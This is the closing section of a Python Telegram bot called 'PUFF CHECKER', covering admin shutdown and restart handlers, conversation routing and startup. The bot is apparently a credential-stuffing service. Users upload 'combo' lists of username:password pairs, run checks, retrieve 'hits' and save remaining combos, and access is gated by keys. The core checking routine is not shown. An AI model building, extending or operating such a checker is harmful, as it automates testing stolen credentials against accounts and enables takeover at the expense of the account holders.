async def cb_adm_shutdown_confirm(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    q = update.callback_query
    await q.answer()
    for uid, sess in list(active_sessions.items()):
        if sess.get("running"):
            sess["stop_flag"] = True
            remaining = list(sess["combo"])
            if remaining:
                Path(f"remaining_{uid}.txt").write_text(
                    "\n".join(f"{u}:{p}" for u, p in remaining), encoding="utf-8"
                )
            await _safe_send(ctx.bot, uid, "⚠️ Bot is shutting down. Your remaining combos have been saved.")
    save_all()
    try:
        await q.edit_message_text("🛑 Shutting down...")
    except TelegramError:
        pass
    os._exit(0)
    return ConversationHandler.END

async def cb_adm_restart(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    q = update.callback_query
    await q.answer()
    if not is_admin(q.from_user.id):
        await q.answer("🚫", show_alert=True); return ConversationHandler.END
    try:
        await q.edit_message_text("🔄 *RESTART BOT*\n\nAre you sure?", parse_mode=ParseMode.MARKDOWN, reply_markup=confirm_kb("adm_restart_confirm"))
    except TelegramError:
        pass
    return ST_ADMIN_RESTART_CONFIRM

async def cb_adm_restart_confirm(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> int:
    q = update.callback_query
    await q.answer()
    for uid, sess in list(active_sessions.items()):
        if sess.get("running"):
            sess["stop_flag"] = True
            await _safe_send(ctx.bot, uid, "⚠️ Bot is restarting. Your session has been saved.")
    save_all()
    try:
        await q.edit_message_text("🔄 Restarting...")
    except TelegramError:
        pass
    os.execv(sys.executable, [sys.executable] + sys.argv)
    return ConversationHandler.END

# ══════════════════════════════════════════════════════════════════════════════
# ERROR HANDLER
# ══════════════════════════════════════════════════════════════════════════════
async def error_handler(update: object, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    err = ctx.error
    if isinstance(err, RetryAfter):
        log.warning(f"Flood control — retry after {err.retry_after}s")
        await asyncio.sleep(err.retry_after)
    else:
        log.error(f"PTB error: {err}", exc_info=err)

# ══════════════════════════════════════════════════════════════════════════════
# APPLICATION BUILDER
# ══════════════════════════════════════════════════════════════════════════════
async def _on_startup(app: Application) -> None:
    await app.bot.set_my_commands([
        BotCommand("start", "Open PUFF CHECKER / enter key"),
        BotCommand("menu",  "Main menu"),
        BotCommand("admin", "Admin panel"),
    ])
    log.info(Fore.CYAN + "PUFF CHECKER — armed. polling.")

def build_app() -> Application:
    app = (
        ApplicationBuilder()
        .token(BOT_TOKEN)
        .post_init(_on_startup)
        .build()
    )

    # ── KEY CONVERSATION ──────────────────────────────────────────────────────
    key_conv = ConversationHandler(
        entry_points=[CommandHandler("start", cmd_start)],
        states={ST_AWAIT_KEY: [MessageHandler(filters.TEXT & ~filters.COMMAND, handle_key_input)]},
        fallbacks=[CommandHandler("start", cmd_start)],
        per_chat=False, per_user=True,
    )

    # ── SINGLE CHECK ──────────────────────────────────────────────────────────
    single_conv = ConversationHandler(
        entry_points=[CallbackQueryHandler(cb_single_check_entry, pattern="^single_check$")],
        states={
            ST_SINGLE_CHECK_USER: [MessageHandler(filters.TEXT & ~filters.COMMAND, handle_single_user)],
            ST_SINGLE_CHECK_PASS: [MessageHandler(filters.TEXT & ~filters.COMMAND, handle_single_pass)],
        },
        fallbacks=[CallbackQueryHandler(cb_back_main, pattern="^back_main$")],
        per_chat=False, per_user=True,
    )

    # ── ADMIN BAN ─────────────────────────────────────────────────────────────
    ban_conv = ConversationHandler(
        entry_points=[CallbackQueryHandler(cb_adm_ban, pattern="^adm_ban$")],
        states={
            ST_ADMIN_BAN_ID:     [MessageHandler(filters.TEXT & ~filters.COMMAND, adm_ban_id)],
            ST_ADMIN_BAN_REASON: [MessageHandler(filters.TEXT & ~filters.COMMAND, adm_ban_reason)],
        },
        fallbacks=[CallbackQueryHandler(cb_admin_panel, pattern="^admin_panel$")],
        per_chat=False, per_user=True,
    )

    # ── ADMIN TEMP BAN ────────────────────────────────────────────────────────
    tempban_conv = ConversationHandler(
        entry_points=[CallbackQueryHandler(cb_adm_tempban, pattern="^adm_tempban$")],
        states={
            ST_ADMIN_TEMPBAN_ID:     [MessageHandler(filters.TEXT & ~filters.COMMAND, adm_tempban_id)],
            ST_ADMIN_TEMPBAN_DUR:    [MessageHandler(filters.TEXT & ~filters.COMMAND, adm_tempban_dur)],
            ST_ADMIN_TEMPBAN_REASON: [MessageHandler(filters.TEXT & ~filters.COMMAND, adm_tempban_reason)],
        },
        fallbacks=[CallbackQueryHandler(cb_admin_panel, pattern="^admin_panel$")],
        per_chat=False, per_user=True,
    )

    # ── ADMIN UNBAN ───────────────────────────────────────────────────────────
    unban_conv = ConversationHandler(
        entry_points=[CallbackQueryHandler(cb_adm_unban, pattern="^adm_unban$")],
        states={ST_ADMIN_UNBAN_ID: [MessageHandler(filters.TEXT & ~filters.COMMAND, adm_unban_id)]},
        fallbacks=[CallbackQueryHandler(cb_admin_panel, pattern="^admin_panel$")],
        per_chat=False, per_user=True,
    )

    # ── ADMIN DEAUTH ──────────────────────────────────────────────────────────
    deauth_conv = ConversationHandler(
        entry_points=[CallbackQueryHandler(cb_adm_deauth, pattern="^adm_deauth$")],
        states={ST_ADMIN_DEAUTH_ID: [MessageHandler(filters.TEXT & ~filters.COMMAND, adm_deauth_id)]},
        fallbacks=[CallbackQueryHandler(cb_admin_panel, pattern="^admin_panel$")],
        per_chat=False, per_user=True,
    )

    # ── ADMIN USER INFO ───────────────────────────────────────────────────────
    userinfo_conv = ConversationHandler(
        entry_points=[CallbackQueryHandler(cb_adm_userinfo, pattern="^adm_userinfo$")],
        states={ST_ADMIN_USERINFO_ID: [MessageHandler(filters.TEXT & ~filters.COMMAND, adm_userinfo_id)]},
        fallbacks=[CallbackQueryHandler(cb_admin_panel, pattern="^admin_panel$")],
        per_chat=False, per_user=True,
    )

    # ── ADMIN ANNOUNCE ────────────────────────────────────────────────────────
    announce_conv = ConversationHandler(
        entry_points=[CallbackQueryHandler(cb_adm_announce, pattern="^adm_announce$")],
        states={
            ST_ADMIN_ANNOUNCE: [
                MessageHandler(filters.TEXT & ~filters.COMMAND, adm_announce_receive),
                MessageHandler(filters.PHOTO, adm_announce_receive),
                MessageHandler(filters.VIDEO, adm_announce_receive),
            ],
            ST_ADMIN_ANNOUNCE_CONFIRM: [
                CallbackQueryHandler(cb_adm_announce_confirm, pattern="^adm_announce_confirm$"),
            ],
        },
        fallbacks=[CallbackQueryHandler(cb_admin_panel, pattern="^admin_panel$")],
        per_chat=False, per_user=True,
    )

    # ── ADMIN REGEN KEY ───────────────────────────────────────────────────────
    regenkey_conv = ConversationHandler(
        entry_points=[CallbackQueryHandler(cb_adm_regenkey, pattern="^adm_regenkey$")],
        states={ST_ADMIN_REGEN_KEY: [MessageHandler(filters.TEXT & ~filters.COMMAND, adm_regenkey_receive)]},
        fallbacks=[CallbackQueryHandler(cb_admin_panel, pattern="^admin_panel$")],
        per_chat=False, per_user=True,
    )

    # ── SHUTDOWN / RESTART ────────────────────────────────────────────────────
    shutdown_conv = ConversationHandler(
        entry_points=[CallbackQueryHandler(cb_adm_shutdown, pattern="^adm_shutdown$")],
        states={ST_ADMIN_SHUTDOWN_CONFIRM: [CallbackQueryHandler(cb_adm_shutdown_confirm, pattern="^adm_shutdown_confirm$")]},
        fallbacks=[CallbackQueryHandler(cb_admin_panel, pattern="^admin_panel$")],
        per_chat=False, per_user=True,
    )
    restart_conv = ConversationHandler(
        entry_points=[CallbackQueryHandler(cb_adm_restart, pattern="^adm_restart$")],
        states={ST_ADMIN_RESTART_CONFIRM: [CallbackQueryHandler(cb_adm_restart_confirm, pattern="^adm_restart_confirm$")]},
        fallbacks=[CallbackQueryHandler(cb_admin_panel, pattern="^admin_panel$")],
        per_chat=False, per_user=True,
    )

    # Register all conversations first (highest priority)
    for conv in (
        key_conv, single_conv, ban_conv, tempban_conv, unban_conv,
        deauth_conv, userinfo_conv, announce_conv, regenkey_conv,
        shutdown_conv, restart_conv,
    ):
        app.add_handler(conv)

    # Commands
    app.add_handler(CommandHandler("menu",  cmd_menu))
    app.add_handler(CommandHandler("admin", cmd_admin))

    # Simple callback handlers — ordered most-specific first to avoid prefix clash
    simple_cbs = [
        ("^back_main$",          cb_back_main),
        ("^admin_panel$",        cb_admin_panel),
        ("^upload_combo$",       cb_upload_combo),
        ("^start_check$",        cb_start_check),
        ("^stop_check$",         cb_stop_check),
        ("^get_hits$",           cb_get_hits),
        ("^my_stats$",           cb_my_stats),
        ("^clear_session$",      cb_clear_session),
        ("^announcements$",      cb_announcements),
        ("^help$",               cb_help),
        ("^adm_active$",         cb_adm_active),
        ("^adm_gstats$",         cb_adm_gstats),
        ("^adm_exporthits$",     cb_adm_exporthits),
        ("^adm_ul_",             cb_adm_userlist),
        ("^adm_logs_",           cb_adm_logs),
    ]
    for pattern, handler in simple_cbs:
        app.add_handler(CallbackQueryHandler(handler, pattern=pattern))

    # Combo upload — text or document, only when flag set
    app.add_handler(MessageHandler(
        (filters.Document.TXT | (filters.TEXT & ~filters.COMMAND)),
        handle_combo_message,
    ))

    app.add_error_handler(error_handler)
    return app

# ══════════════════════════════════════════════════════════════════════════════
# ENTRY POINT
# ══════════════════════════════════════════════════════════════════════════════
def main() -> None:
    load_all()
    app = build_app()

    try:
        if WEBHOOK_URL:
            app.run_webhook(
                listen="0.0.0.0",
                port=8443,
                url_path=BOT_TOKEN,
                webhook_url=f"{WEBHOOK_URL}/{BOT_TOKEN}",
            )
        else:
            app.run_polling(drop_pending_updates=True)
    except KeyboardInterrupt:
        log.info("KeyboardInterrupt — flushing persistence...")
        save_all()
        log.info("Done. Bye.")
        sys.exit(0)

if __name__ == "__main__":
    main()
